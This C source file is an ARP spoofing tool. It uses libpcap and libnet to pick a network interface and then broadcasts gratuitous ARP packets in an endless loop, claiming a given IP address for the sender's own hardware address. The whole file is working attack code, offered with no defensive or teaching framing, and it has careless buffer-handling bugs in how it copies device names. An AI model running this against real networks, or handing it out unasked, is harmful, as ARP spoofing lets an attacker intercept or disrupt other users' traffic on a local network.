#include <stdio.h>
#include <string.h>
#include <err.h>
#include <libnet.h>
#include <pcap.h>
#include <arpa/inet.h>


#define ERRBUF_SIZE 500
#define IP_MAX_SIZE 16

void usage() {
    printf("./arpspoofing <IP>\n");
    printf("The ARP messages will be sent as gratuitous ARP on broadcast\n");
}

int main(int argc, char *argv[]) {
    if (argc < 2) {
        usage();
        exit(1);
    }


    /* 1 - CHOOSING DEVICE */

    pcap_if_t *all_dev, *dev;
    char *dev_name;
    char err_buf[ERRBUF_SIZE], dev_list[30][2];

    if (pcap_findalldevs(&all_dev, err_buf)) {
        fprintf(stderr, "Unable to find devices %s", err_buf);
        exit(1);
    }

    if (all_dev == NULL) {
        fprintf(stderr, "No device found. Please run as root\n");
        exit(1);
    }

    int c = 1;

    for (dev = all_dev; dev != NULL; dev = dev->next) {
        printf("#%d %s : %s\n", c, dev->name, dev->description);
        if (dev->name != NULL) {
            strncpy(dev_list[c], dev->name, strlen(dev->name));
        }
        c++;
    }

    printf("Please choose the monitoring device (e.g. en0):\n");
    dev_name = malloc(20);
    fgets(dev_name, 20, stdin);
    *(dev_name + strlen(dev_name) - 1) = '\0';


    /* 2 - SETTING UP LIBNET AND HARDWARE ADDRESS */

    libnet_t *context;
    if ((context = libnet_init(LIBNET_LINK, dev_name, err_buf)) == NULL) {
        errx(1, "%s", err_buf);
    }

    // convert source ip to binary form
    char srcipstring[IP_MAX_SIZE];
    strncpy(srcipstring, argv[1], IP_MAX_SIZE);
    uint32_t srcipaddr;
    inet_pton(AF_INET, srcipstring, &srcipaddr);

    // get hardware addresses
    uint8_t *srchdaddr = (uint8_t*) libnet_get_hwaddr(context);
    uint8_t desthdaddr[6];
    memset(desthdaddr, 255, 6); // The dest IP adress is ff:ff:ff:ff:ff:ff


    /* 3 - INJECT ARP */

    int i = 1;

    while(1) {
        libnet_build_arp(
            ARPHRD_ETHER, // hardware addr type
            ETHERTYPE_IP, // protocol addr type
            6, // hardware addr size
            4, // protocol addr size

            // test with 2
            1, // operation type (example : 2 for gratuitous ARP)

            srchdaddr, // sender hardware addr
            (uint8_t*) &srcipaddr, // sender protocol addr
            desthdaddr, // target hardware addr
            (uint8_t*) &srcipaddr, // target protocol addr
            NULL, // payload
            0, // payload length
            context, // pointer to libnet context
            0 // header protocol tag (0 to build a new one)
        );

        libnet_build_ethernet(
            desthdaddr, // destination ethernet address
            srchdaddr, // source ethernet address
            ETHERTYPE_ARP, // upper layer protocol type
            NULL, //  payload
            0, // payload length
            context, // pointer to libnet context
            0 // header protocol tag (0 to build a new one)
        );

        if (libnet_write(context) < 0) {
            errx(1, "Error during packet injection");
        }

        libnet_clear_packet(context);

        sleep(2);

        printf(" Number of injections: %d\r", i++);
        fflush(stdout);
    }

    printf(" Number of injections: %d\n", i);

    return 0;
}
